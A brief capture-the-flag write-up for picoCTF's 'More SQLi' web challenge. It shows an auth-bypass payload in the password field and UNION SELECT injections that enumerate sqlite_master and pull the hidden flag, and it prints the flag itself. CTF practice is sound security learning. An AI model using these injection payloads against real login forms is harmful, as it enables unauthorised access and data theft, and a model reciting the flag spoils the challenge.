# More SQLi — picoCTF

**Category:** Web
**Difficulty:** Medium
**Flag:** `picoCTF{G3tting_5QL_1nJ3c7I0N_l1k3_y0u_sh0ulD_62aa7500}`

---

greeted with login page

tried the usual admin:admin

```
username: admin
password: admin
SQL query: SELECT id FROM users WHERE password = 'admin' AND username = 'admin'
```

input `' OR '1'='1` in password field instead of username as the query starts with password

```
' UNION SELECT 1,sql,3 FROM sqlite_master WHERE type='table' --
```

![](../screenshots/1.png)

```
' UNION SELECT id,info,3 FROM hints --
```

![](../screenshots/2.png)

```
' UNION SELECT id,flag,3 FROM more_table --
```

![](../screenshots/3.png)

flag captured :>

```
picoCTF{G3tting_5QL_1nJ3c7I0N_l1k3_y0u_sh0ulD_62aa7500}
```
